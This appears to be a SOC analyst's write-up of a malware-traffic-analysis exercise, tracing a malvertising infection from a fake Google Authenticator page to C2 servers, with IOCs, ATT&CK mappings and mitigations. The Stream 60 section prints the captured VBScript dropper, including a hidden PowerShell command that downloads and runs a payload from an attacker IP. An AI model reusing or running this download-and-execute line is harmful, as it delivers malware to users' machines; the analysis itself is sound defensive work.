# Network Traffic Analysis — Fake Google Authenticator Site

I investigated a pcap from a malvertising-driven malware infection, identified the victim host, C2 infrastructure, extracted 12 IOCs, and cited 8 MITRE ATT&CK techniques from network evidence.

## Table of Contents

- [Scenario](#scenario)
- [Objectives](#objectives)
- [Environment and Tools](#environment-and-tools)
- [Findings](#findings)
- [Analysis Methodology](#analysis-methodology)
- [Conclusions & Recommendations](#conclusions--recommendations)
- [Repository Structure](#repository-structure)
- [References](#references)

---

## Scenario

You work as a SOC analyst. Someone reports a coworker downloaded a suspicious file after searching for Google Authenticator. A malicious Bing ad directed them to a fake Google Authenticator page, which delivered malware. You have the pcap of the associated traffic.

**Related threat intel:**
- [Unit 42 LinkedIn Post](https://www.linkedin.com/posts/unit42_2025-01-22-wednesday-a-malicious-ad-led-activity-7288213662329192450-ky3V/)
- [Unit 42 X Post](https://x.com/Unit42_Intel/status/1882448037030584611)

---

## Objectives

Investigate a pcap from a suspected malware infection to identify the victim host, determine the infection vector, map C2 infrastructure, and identify IOCs.

---

## Environment and Tools

- Wireshark v4.6.4, ran on macOS 26.3.1
- whois
- [pcap file](https://www.malware-traffic-analysis.net/2025/01/22/index.html)
- Network environment: see LAN segment details below

---

## Findings

### LAN Segment Details

| Question              | Answer                                           |
| --------------------- | ------------------------------------------------ |
| LAN Range             | `10.1.17.0/24`                                   |
| LAN Broadcast Address | `10.1.17.255`                                    |
| Victim IP             | `10.1.17.215`                                    |
| Victim MAC            | `00:d0:b7:26:4a:74` (Intel)                      |
| Victim Hostname       | `DESKTOP-L8C5GSJ`                                |
| User Account          | `shutchenson`                                    |
| AD Domain             | `BLUEMOONTUESDAY` / `bluemoontuesday.com`        |
| Domain Controller     | `10.1.17.2`, `WIN-GSH54QLW48D`                   |
| Fake Domain           | `google-authenticator.burleson-appliance.net`    |
| C2 IPs                | `45.125.66.32`, `5.252.153.241`, `45.125.66.252` |
| Gateway               | `10.1.17.1`                                      |

### Indicators of Compromise

| Indicator | Type | Context |
|-----------|------|---------|
| `82.221.136.26` | IP | Initial payload delivery server. Hosted fake Google Authenticator page (`authenticatoor.org`) |
| `5.252.153.241` | IP | C2 + staging server. Delivered payloads and received post-infection callback. |
| `45.125.66.32` | IP | C2 server. Ongoing command and control on port 2917 with self-signed TLS cert |
| `45.125.66.252` | IP | C2 server. Same /24 as `45.125.66.32`, port 443, self-signed TLS cert, no SNI |
| `authenticatoor.org` | Domain | Typosquat of "authenticator". Initial lure domain, resolved to `82.221.136.26` |
| `google-authenticator.burleson-appliance.net` | Domain | Fake Google Authenticator page served via Cloudflare (`104.21.64.1`) |
| `http://5.252.153.241/api/file/get-file/264872` | URL | VBScript dropper delivery endpoint |
| `http://5.252.153.241/api/file/get-file/29842.ps1` | URL | PowerShell second-stage payload delivery endpoint |
| `http://5.252.153.241/1517096937` | URL | C2 beaconing with a host-unique identifier (returned 404) |
| `29842.ps1` | Filename | PowerShell script. Second-stage payload, executed in memory via `iex` |
| `2917` | Port | Non-standard port used for C2 communication to `45.125.66.32` |
| `Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 10.0; Win64; x64; Trident/7.0; .NET4.0C; .NET4.0E; .NET CLR 2.0.50727; .NET CLR 3.0.30729; .NET CLR 3.5.30729)` | User-Agent | Outdated IE7 string used by VBScript dropper request |

### MITRE ATT&CK Techniques

| Tactic | ID | Technique | Observation | Evidence Source |
|--------|----|-----------|-------------|----------------|
| Resource Development | [T1583.008](https://attack.mitre.org/techniques/T1583/008/) | Acquire Infrastructure: Malvertising | Link appeared in a malicious Bing ad leading to fake Google Authenticator page | Scenario |
| Execution | [T1204.002](https://attack.mitre.org/techniques/T1204/002/) | User Execution: Malicious File | User downloaded and executed malicious file from fake page | Scenario |
| Execution | [T1059.005](https://attack.mitre.org/techniques/T1059/005/) | Command and Scripting Interpreter: Visual Basic | VBScript dropper fetched from `5.252.153.241` created shell object and launched hidden PowerShell | pcap (stream 60) |
| Execution | [T1059.001](https://attack.mitre.org/techniques/T1059/001/) | Command and Scripting Interpreter: PowerShell | `iex` + `DownloadString` download cradle executed `29842.ps1` in memory | pcap (stream 60) |
| Command and Control | [T1105](https://attack.mitre.org/techniques/T1105/) | Ingress Tool Transfer | VBScript dropper and PowerShell payload downloaded from `5.252.153.241` | pcap (streams 60, 61) |
| Command and Control | [T1071.001](https://attack.mitre.org/techniques/T1071/001/) | Application Layer Protocol: Web Protocols | HTTP GET callbacks to `5.252.153.241` for payload delivery and C2 beaconing | pcap (streams 60, 61, 162) |
| Command and Control | [T1573](https://attack.mitre.org/techniques/T1573/) | Encrypted Channel | TLS with self-signed certificates used for C2 to `45.125.66.32` and `45.125.66.252` | pcap (TLS handshake analysis) |
| Command and Control | [T1571](https://attack.mitre.org/techniques/T1571/) | Non-Standard Port | C2 traffic to `45.125.66.32` over port 2917 | pcap (TCP conversations) |

### Infection Chain Summary

1. **T+0s:** User searches for Google Authenticator, clicks a malicious Bing ad (T1583.008, T1204.002)
2. **T+39s:** Victim connects to fake Google Authenticator page at `82.221.136.26` (`authenticatoor.org`) over HTTPS. 2.3 MB delivered in initial malicious download
3. **T+60s:** Malware executes VBScript dropper (T1059.005), which downloads `29842.ps1` (T1105) from `5.252.153.241` over HTTP (T1071.001) and runs it in a hidden PowerShell window via `iex` (T1059.001). Decoy `azure.microsoft.com` page opens
4. **T+889s:** PowerShell payload establishes C2 communication with `45.125.66.32` on port 2917 (T1571) using TLS with a self-signed cert (T1573). Repeating triplet connection pattern with ~2.7 MB inbound per cycle.
5. **T+917s:** C2 communication established with `45.125.66.252` on port 443 with self-signed TLS (T1573). Lower traffic volume and different connection pattern than `.32`, suggesting a different function within the same C2 infrastructure.

---

## Analysis Methodology

### Data and Environment Setup

I downloaded the pcap file from [malware-traffic-analysis.net](https://www.malware-traffic-analysis.net/2025/01/22/index.html) and loaded into Wireshark.

### Initial Traffic Inspection

I ran `Statistics -> Capture File Properties` and documented the results below:

<details><summary>Capture File Properties</summary>

| Property | Value |
|----------|-------|
| Filename | `2025-01-22-traffic-analysis-exercise.pcap` |
| File Size | 26 MB |
| Format | pcap (Ethernet) |
| Packets | 39,427 |
| First Packet | 2025-01-22 14:44:56 |
| Last Packet | 2025-01-22 15:38:18 |
| Duration | 53 min 22 sec |
| Avg Packets/sec | 12.3 |
| Avg Packet Size | 663 B |
| SHA256 | `e59db1c07c6fdefafa0abdbca03248c341cdc36c09c34753204d3162802a3586` |

</details>

I ran `Statistics → Protocol Hierarchy` to assess the distribution of protocols. I noticed that raw binary accounts for only .05% of packets, but 25% of bytes which is suspicious.

![Protocol Hierarchy](screenshots/01-protocol-hierarchy.png)

<details><summary>Protocol Hierarchy</summary>

| Protocol | % Packets | % Bytes | Notes |
|----------|-----------|---------|-------|
| TCP | 93.21% | 2.89% | Majority of connections |
| TLS | 14.02% | 61.61% | Encrypted traffic. Majority of data transferred through this protocol. |
| DNS | 3.83% | 0.49% | Name resolution activity |
| HTTP | 3.18% | 1.17% | Unencrypted web traffic |
| QUIC | 1.14% | 1.14% | UDP-based encrypted traffic (likely browser) |
| LDAP | 1.26% | 1.35% | Active Directory queries: expected in AD environment |
| Kerberos | 0.13% | 0.28% | AD authentication |
| ARP | 0.86% | 0.04% | Normal LAN activity |
| SMB2 | 0.75% | 0.31% | File sharing: internal AD traffic |
| NBNS | 0.21% | 0.02% | NetBIOS name resolution |
| DHCP | 0.01% | 0.005% | IP assignment: used for victim identification |
| Data (raw) | 0.05% | 25.00% | 21 packets carrying 6.5 MB. Flagged as suspicious. |

</details>

I ran `Statistics → Conversations` and sorted by bytes to identify which IP pairs were transferring the most data. Three external IPs stood out for high data volume: `45.125.66.32` (10.2 MB), `5.252.153.241` (6.8 MB), and `45.125.66.252` (2.3 MB).

![TCP Conversations](screenshots/02-tcp-conversations-by-bytes.png)

### Victim Identification

I filtered for `dhcp` and expanded the DHCP ACK packet details. The field "Your (client) IP address" confirmed the victim IP to be `10.1.17.215`. The "Client MAC address" field showed `00:d0:b7:26:4a:74`.

![Victim IP and MAC Identification](screenshots/03-victim-identification.png)

I then filtered for `nbns` to determine the Host Name to be `DESKTOP-L8C5GSJ` in the packet details.

![Hostname Identification](screenshots/07-nbns-hostname-identification.png)

From there I filtered for `kerberos.CNameString`, from which I identified the username, `shutchenson`.

![Username Identification](screenshots/08-kerberos-username-identification.png)

| Detail | Value |
|--------|-------|
| Victim IP | `10.1.17.215` |
| Victim MAC | `00:d0:b7:26:4a:74` |
| Host Name | `DESKTOP-L8C5GSJ` |
| Username | `shutchenson` |

### Initial Infection Analysis

Based on the scenario, I looked for a page that could be a fake authenticator by filtering for `dns contains "authenticat"`. This surfaced a suspicious URL: `google-authenticator.burleson-appliance.net` at `104.21.64.1`.
I then filtered for `ip.addr == 104.21.64.1 && ip.addr == 10.1.17.215`.

![Initial URL Identification](screenshots/05-url-identification.png)

A legitimate Google authenticator link would not appear on an unrelated .net subdomain. This is likely a legitimate domain that was compromised by the attacker. A WHOIS lookup shows that the domain resolves to a Cloudflare IP, masking the origin server and complicating takedown.

I noted that the connection began at: `2025-01-22T14:45:34.800333000-0500` and sent 42 packets total.

### C2 Infrastructure Analysis

#### WHOIS Lookups

##### 82.221.136.26

| Attribute | Value |
|-----------|-------|
| Organization | Icenetworks Ltd. |
| Country | Iceland |
| Network Name | IS-ICENETWORKS |
| Block Size | /24 |
| Last Modified | 2014-11-05T10:46:28Z |
| Abuse Contact | abuse@orangewebsite.com |
| Red Flags | Server hosted in Iceland, registered to Belize shell company |

<details><summary>Raw WHOIS output</summary>

```
% whois 82.221.136.26
% IANA WHOIS server
% for more information on IANA, visit http://www.iana.org
% This query returned 1 object

refer:        whois.ripe.net
inetnum:      82.0.0.0 - 82.255.255.255
organisation: RIPE NCC
status:       ALLOCATED
whois:        whois.ripe.net
changed:      2002-11
source:       IANA

# whois.ripe.net
inetnum:        82.221.136.0 - 82.221.136.255
netname:        IS-ICENETWORKS
country:        IS
org:            ORG-IL351-RIPE
status:         ASSIGNED PA
mnt-by:         MNT-ADVANIA
created:        2014-08-19T10:59:50Z
last-modified:  2016-11-22T17:39:43Z
source:         RIPE

organisation:   ORG-IL351-RIPE
org-name:       Icenetworks Ltd.
org-type:       OTHER
address:        60 Market Square
address:        Belize City, Belize
abuse-c:        OTD3-RIPE
created:        2014-11-05T10:30:10Z
last-modified:  2014-11-05T10:46:28Z
source:         RIPE # Filtered

role:           OrangeWebsite.com Technical Department
address:        Klapparstigur 7
address:        101 Reykjavik
address:        Iceland
abuse-mailbox:  abuse@orangewebsite.com

route:          82.221.136.0/24
descr:          Advania / Thor Data Center
origin:         AS50613
created:        2023-05-11T14:35:17Z
source:         RIPE
```

</details>

##### 45.125.66.32

| Attribute | Value |
|-----------|-------|
| Organization | HostBaltic Lithuania |
| Country | Lithuania |
| Network Name | HostBaltic-LT |
| Block Size | /24 |
| Last Modified | 2024-04-19T20:54:37Z |
| Abuse Contact | abuse@tele-asia.net |
| Red Flags | Suspicious server country, small block size (256 addresses) |

<details><summary>Raw WHOIS output</summary>

```
% whois 45.125.66.32
inetnum:        45.125.66.0 - 45.125.66.255
netname:        HostBaltic-LT
descr:          HostBaltic Lithuania
country:        LT
abuse-c:        HBA11-AP
status:         ALLOCATED NON-PORTABLE
mnt-by:         MAINT-HK-TELEASIA
last-modified:  2024-04-19T20:54:37Z
source:         APNIC

irt:            IRT-TELE-ASIA
address:        Tele Asia Limited
address:        Unit 211, 2/F, Poly Centre
address:        Fanling, NT, Hong Kong
abuse-mailbox:  abuse@tele-asia.net
remarks:        abuse@tele-asia.net is invalid
source:         APNIC

role:           Host Baltic Abuse
address:        Draugystes g. 19, Kaunas, 51230
country:        LT
e-mail:         admin@serveroffer.lt
source:         APNIC

route:          45.125.66.0/24
origin:         AS133398
country:        LT
source:         APNIC
```

</details>

##### 45.125.66.252

| Attribute | Value |
|-----------|-------|
| Organization | HostBaltic Lithuania |
| Country | Lithuania |
| Network Name | HostBaltic-LT |
| Block Size | /24 |
| Last Modified | 2024-04-19T20:54:37Z |
| Abuse Contact | abuse@tele-asia.net |
| Red Flags | Same /24 as confirmed C2 IP `45.125.66.32` |

Same hosting block as `45.125.66.32` — see WHOIS output above.

##### 5.252.153.241

| Attribute | Value |
|-----------|-------|
| Organization | Partner Hosting LTD |
| Country | Netherlands |
| Network Name | ALTAWK-AMS5 |
| Block Size | /24 |
| Created | 10/2024 |
| Abuse Contact | abuse@tele-asia.net |
| Red Flags | Virtual address indicates shell company, small hosting block, recent create date |

<details><summary>Raw WHOIS output</summary>

```
% whois 5.252.153.241
inetnum:        5.252.153.0 - 5.252.153.255
netname:        ALTAWK-AMS5
country:        NL
org:            ORG-PHL16-RIPE
status:         ASSIGNED PA
created:        2024-10-23T12:22:36Z
last-modified:  2026-02-27T17:21:37Z
source:         RIPE

organisation:   ORG-PHL16-RIPE
org-name:       Partner Hosting LTD
country:        GB
org-type:       OTHER
address:        71-75 Shelton Street
address:        Covent Garden, WC2H 9JQ
address:        London, United Kingdom
source:         RIPE # Filtered

role:           NOC
address:        noc@altawk.com
source:         RIPE # Filtered
```

</details>

#### Connection Analysis

I analyzed each of the four suspicious IPs individually in the sections below.

##### 45.125.66.32

I filtered for `ip.addr == 10.1.17.215 && ip.addr == 45.125.66.32`, then navigated to `Statistics → Conversations → TCP`. I found that all 9 TCP streams use destination **port 2917** (T1571) which is not a commonly used port. I also noticed that streams came in groups of 3, starting with a large server → victim stream, then smaller streams. Most of this data coming from the server indicates that the server is pushing data to the victim. These transfers occurred at roughly regular intervals within each cluster.

![TCP Conversations 45.125.66.32](screenshots/06-suspicious-ips.png)

<details>
<summary>Raw Conversation Data — 45.125.66.32</summary>

| Stream | Src Port | Dst Port | Packets | Bytes A→B | Bytes B→A | Rel Start (s) | Duration (s) |
|--------|----------|----------|---------|-----------|-----------|---------------|--------------|
| 262 | 49792 | 2917 | 2,845 | 56,746 | 2,702,061 | 889.6 | 2.41 |
| 284 | 49818 | 2917 | 190 | 125,084 | 8,058 | 903.3 | 3.96 |
| 287 | 49821 | 2917 | 593 | 13,405 | 520,344 | 912.1 | 6.39 |
| 340 | 49877 | 2917 | 2,881 | 58,829 | 2,702,169 | 2,420.4 | 2.45 |
| 367 | 49908 | 2917 | 183 | 123,996 | 7,661 | 2,432.9 | 3.98 |
| 368 | 49909 | 2917 | 593 | 13,594 | 520,445 | 2,441.7 | 4.38 |
| 371 | 49912 | 2917 | 2,869 | 57,869 | 2,702,331 | 2,584.8 | 2.53 |
| 401 | 49949 | 2917 | 189 | 123,847 | 8,116 | 2,597.1 | 3.96 |
| 402 | 49950 | 2917 | 597 | 13,707 | 520,278 | 2,605.9 | 4.29 |

</details>

I filtered for `tls.handshake.type == 1 && ip.src == 10.1.17.215 && ip.dst == 45.125.66.32` and checked a Client Hello packet details. I identified the SNI to be: `45.125.66.32`. It is irregular as we would typically expect to see a domain name, not an IP address.

![TLS SNI as IP Identification](screenshots/11-client-hello-ip-as-sni-45.125.66.32.png)

I then filtered for `tls.handshake.type == 11 && ip.src == 45.125.66.32`. I opened one of the packet details and noticed that the certificate was self-signed, not from a legitimate Certificate Authority, and that the country code was `XX` and that the state and city fields were `N/A`. This indicates that the attacker generated a throwaway certificate (T1573).

![Self-Signed Certificate 45.125.66.32](screenshots/10-self-signed-cert-45.125.66.32.png)

**Conclusion: Confirmed C2** (T1571, T1573)

##### 45.125.66.252

I filtered for `ip.addr == 10.1.17.215 && ip.addr == 45.125.66.252`, then navigated to `Statistics → Conversations → TCP`. Traffic was on port 443 with lower volume than the other C2 IP (KB range rather than MB). I also noticed a pattern where the packets were timed in groups of 2 or 4.

I filtered for `tls.handshake.type == 1 && ip.src == 10.1.17.215 && ip.dst == 45.125.66.252` and checked the Client Hello packet details. I saw the same pattern which I observed with `45.125.66.32`: No SNI extension was present and the client connected directly by IP with no domain name.

![TLS Client Hello No SNI](screenshots/12-client-hello-no-sni-45.125.66.252.png)

I then filtered for `tls.handshake.type == 11 && ip.src == 45.125.66.252` and inspected the server certificate. The certificate was self-signed with `countryName=XX`, `stateOrProvinceName=N/A`, `localityName=N/A`, and `commonName=45.125.66.252: Self-signed certificate`. This was an identical pattern to the `45.125.66.32` certificate (T1573).

![Self-Signed Certificate 45.125.66.252](screenshots/09-self-signed-cert-45.125.66.252.png)

**Conclusion: Confirmed C2** (T1573)

##### 5.252.153.241

I filtered for `ip.addr == 10.1.17.215 && ip.addr == 5.252.153.241`, then navigated to `Statistics → Conversations → TCP`. I identified 3 streams, with a few large Server→Victim transfers, with no regular timing pattern. These streams were HTTP, so I analyzed the contents of each below.

**Stream 60**

| Field | Value | Notes |
|-------|-------|-------|
| Request | `GET /api/file/get-file/264872 HTTP/1.1` | |
| User-Agent | `Mozilla/4.0 (compatible; MSIE 7.0; ...)` | Outdated IE7 string |
| Server | `X-Powered-By: Express` | Node.js |
| Response Size | 417 bytes | |
| Content | VBScript component | |

![Stream 60 VBScript Dropper](screenshots/15-stream60-vbscript-dropper.png)

**VBScript execution chain:**

```vbscript
Set objShell = CreateObject("Wscript.Shell")
objShell.Run "cmd /c start /min powershell -NoProfile -WindowStyle Hidden -Command ""iex (new-object System.Net.WebClient).'DownloadString'('http://5.252.153.241:80/api/file/get-file/29842.ps1') #URL: https://teams.microsoft.com""", 0, True
objShell.Run "cmd /c start https://azure.microsoft.com", 0, False
```

1. Creates a Windows shell object: `CreateObject("Wscript.Shell")`
2. Launches hidden PowerShell: `cmd /c start /min powershell -NoProfile -WindowStyle Hidden`
3. Opens decoy page `https://azure.microsoft.com` to appear legitimate
4. Downloads and executes payload in memory: `iex (new-object System.Net.WebClient).'DownloadString'('http://5.252.153.241:80/api/file/get-file/29842.ps1')`
5. Appends `#URL: https://teams.microsoft.com` as a comment to disguise the command

**Conclusion:** This is the dropper (T1059.005), which launches a hidden PowerShell session (T1059.001) that downloads (T1105) and executes the real payload.

**Stream 61**

| Field | Value | Notes |
|-------|-------|-------|
| Request | `GET /api/file/get-file/29842.ps1 HTTP/1.1` | |
| Host | `5.252.153.241` | |
| User-Agent | None | Request made by malware, not a browser |
| Content-Type | `application/octet-stream` | Raw binary, not a webpage |
| Response Size | 5.3 MB | |

**Conclusion:** Second-stage payload, downloaded (T1105) and executed in memory via `iex` (T1059.001). Never written to disk.

**Stream 162**

| Field | Value |
|-------|-------|
| Request | `GET /1517096937 HTTP/1.1` |
| Response | `404 Not Found` |
| URL Pattern | Numeric ID only — no `/api/file/get-file/` path |
| Timing | ~9 minutes after initial infection |

![Stream 162 C2 Beacon 404](screenshots/16-stream162-c2-beacon-404.png)

**Conclusion:** Malware attempted C2 beaconing (T1071.001); server didn't have the file.

##### 82.221.136.26

I filtered for `ip.addr == 10.1.17.215 && ip.addr == 82.221.136.26`, then navigated to `Statistics → Conversations → TCP`. I found a single stream on port 443, with 2.3 MB transferred inbound (B→A). This connection starts at T+39s, making it the earliest external connection of the four suspicious IPs.

I filtered for `tls.handshake.type == 1 && ip.src == 10.1.17.215 && ip.dst == 82.221.136.26` and checked the Client Hello packet details. I identified the SNI to be `authenticatoor.org`, presumably a typosquat of "authenticator". The TLS version was 1.2.

![Authenticatoor SNI Packet List](screenshots/13-authenticatoor-sni-packet-list.png)
![Authenticatoor SNI Packet Detail](screenshots/14-authenticatoor-sni-packet-detail.png)

I then filtered for `tls.handshake.type == 11 && ip.src == 82.221.136.26` to inspect the server certificate, but the filter returned no results. The SNI alone is sufficient to confirm this connection is malicious.

**Conclusion:** Initial payload delivery server, whichserved the fake Google Authenticator page. Not C2, as there was no post-infection communication pattern observed.

### Cross-referencing threat intel

Many of the same IOCs appear in both this pcap and the Unit 42 threat intel: `5.252.153.241`, `45.125.66.32`, `45.125.66.252`, port 2917, the self-signed certs, and the `/api/file/get-file/` URL pattern. This confirms that this is the same threat actor.

However there are differences between the two scenarios. Different subdomains on `burleson-appliance.net` are used, different numeric callback IDs are used, and the initial filenames are different. Unit 42 also found file SHA256 hashes, persistence through running TeamViewer.exe every time the user logs in, and DLL sideloading. The pcap analysis in this report is limited to analyzing network packets, so these details are not observable in this case.

---

## Conclusions & Recommendations

### Summary

This incident began when a user searched for Google Authenticator on Bing and clicked a malicious ad that redirected to a fake download page hosted on the compromised domain, `burleson-appliance.net`. The downloaded file executed a VBScript dropper that launched a hidden PowerShell session, which downloaded and executed a payload. The payload then established encrypted C2 communication with two IPs in the same Lithuanian hosting block, `45.125.66.32` on port 2917 and `45.125.66.252` on port 443, both using self-signed TLS certificates. A third IP, `5.252.153.241`, served as both the staging server for payload delivery and a C2 beaconing endpoint.

Cross-referencing with Unit 42 campaign reporting confirms this is part of a broader malvertising campaign targeting multiple software brands (Microsoft Teams, Google Authenticator) through Bing ads and shared infrastructure.

### Recommendations

**1. Deploy ad-blocking on enterprise browsers ([M1056](https://attack.mitre.org/mitigations/M1056/), [M1021](https://attack.mitre.org/mitigations/M1021/))**
The infection chain started with a malicious Bing ad. Browser-level ad-blocking or DNS-based ad filtering would have prevented the user from reaching the fake download page.

**2. Restrict script execution via Attack Surface Reduction rules ([M1040](https://attack.mitre.org/mitigations/M1040/))**
The VBScript dropper executed via `wscript.exe` and spawned a hidden PowerShell process. Windows ASR rules can block VBScript and JavaScript from launching child processes, which would have broken the execution chain.

**3. Enforce PowerShell Constrained Language Mode and script signing ([M1045](https://attack.mitre.org/mitigations/M1045/), [M1038](https://attack.mitre.org/mitigations/M1038/))**
The second-stage payload was executed in memory via `iex` + `DownloadString`, which is a well-known PowerShell download cradle. Requiring signed scripts and enabling Constrained Language Mode would have prevented this execution method. PowerShell script block logging should also be enabled to capture the full command text for detection.

**4. Filter outbound traffic to unapproved external destinations ([M1037](https://attack.mitre.org/mitigations/M1037/))**
The malware downloaded payloads from `5.252.153.241` over HTTP and established C2 over TLS to two IPs in a Lithuanian hosting block. Restricting outbound HTTP/HTTPS connections from endpoints to only approved destinations, particularly from processes like `powershell.exe` and `wscript.exe`, would have blocked both the payload download and the C2 communication.

**5. Block outbound traffic on non-standard ports ([M1030](https://attack.mitre.org/mitigations/M1030/))**
C2 traffic to `45.125.66.32` used port 2917, which is a non-standard port. Firewall rules should restrict outbound traffic to only necessary ports (80, 443, and application-specific ports) per network segment. This would have blocked the primary C2 channel.

**6. Deploy SSL/TLS inspection to detect self-signed certificates ([M1020](https://attack.mitre.org/mitigations/M1020/))**
Both C2 channels used self-signed TLS certificates with placeholder values (`countryName=XX`, `localityName=N/A`). TLS inspection at the network perimeter would flag connections to servers presenting self-signed or untrusted certificates, enabling detection of encrypted C2 traffic that would otherwise be invisible.

**7. Deploy network intrusion prevention with IOC-based signatures ([M1031](https://attack.mitre.org/mitigations/M1031/))**
The C2 beaconing to `5.252.153.241` used a predictable URL pattern (`/<numeric_host_id>`) with regular callback intervals. Network IDS/IPS signatures targeting known C2 patterns would provide an additional detection layer.

**8. Conduct user awareness training on malvertising risks ([M1017](https://attack.mitre.org/mitigations/M1017/))**
The user initiated the infection by downloading a file from a site reached through a search engine ad. Training should cover the risk of clicking sponsored search results, verifying software download sources against official vendor URLs, and reporting suspicious downloads to the SOC.

---

## Repository Structure

```
network-traffic-analysis/
├── README.md
├── screenshots/
│   ├── 01-protocol-hierarchy.png
│   ├── 02-tcp-conversations-by-bytes.png
│   ├── ...
│   └── 16-stream162-c2-beacon-404.png
└── evidence/
    └── pcap-file-properties.txt
```

---

## References

- [Malware Traffic Analysis — 2025-01-22 Exercise](https://www.malware-traffic-analysis.net/2025/01/22/index.html)
- [Unit 42 LinkedIn Post — Malicious Bing Ads](https://www.linkedin.com/posts/unit42_2025-01-22-wednesday-a-malicious-ad-led-activity-7288213662329192450-ky3V/)
- [Unit 42 X Post](https://x.com/Unit42_Intel/status/1882448037030584611)
- [MITRE ATT&CK T1583.008 — Acquire Infrastructure: Malvertising](https://attack.mitre.org/techniques/T1583/008/)
- [MITRE ATT&CK T1204.002 — User Execution: Malicious File](https://attack.mitre.org/techniques/T1204/002/)
- [MITRE ATT&CK T1059.001 — Command and Scripting Interpreter: PowerShell](https://attack.mitre.org/techniques/T1059/001/)
- [MITRE ATT&CK T1059.005 — Command and Scripting Interpreter: Visual Basic](https://attack.mitre.org/techniques/T1059/005/)
- [MITRE ATT&CK T1105 — Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
- [MITRE ATT&CK T1071.001 — Application Layer Protocol: Web Protocols](https://attack.mitre.org/techniques/T1071/001/)
- [MITRE ATT&CK T1573 — Encrypted Channel](https://attack.mitre.org/techniques/T1573/)
- [MITRE ATT&CK T1571 — Non-Standard Port](https://attack.mitre.org/techniques/T1571/)
- [MITRE ATT&CK M1056 — Pre-compromise](https://attack.mitre.org/mitigations/M1056/)
- [MITRE ATT&CK M1021 — Restrict Web-Based Content](https://attack.mitre.org/mitigations/M1021/)
- [MITRE ATT&CK M1040 — Behavior Prevention on Endpoint](https://attack.mitre.org/mitigations/M1040/)
- [MITRE ATT&CK M1045 — Code Signing](https://attack.mitre.org/mitigations/M1045/)
- [MITRE ATT&CK M1038 — Execution Prevention](https://attack.mitre.org/mitigations/M1038/)
- [MITRE ATT&CK M1037 — Filter Network Traffic](https://attack.mitre.org/mitigations/M1037/)
- [MITRE ATT&CK M1030 — Network Segmentation](https://attack.mitre.org/mitigations/M1030/)
- [MITRE ATT&CK M1020 — SSL/TLS Inspection](https://attack.mitre.org/mitigations/M1020/)
- [MITRE ATT&CK M1031 — Network Intrusion Prevention](https://attack.mitre.org/mitigations/M1031/)
- [MITRE ATT&CK M1017 — User Training](https://attack.mitre.org/mitigations/M1017/)

## AI Acknowledgement
AI was used for Markdown formatting and MITRE ATT&CK technique citations. All core analysis was conducted and verified by the author.
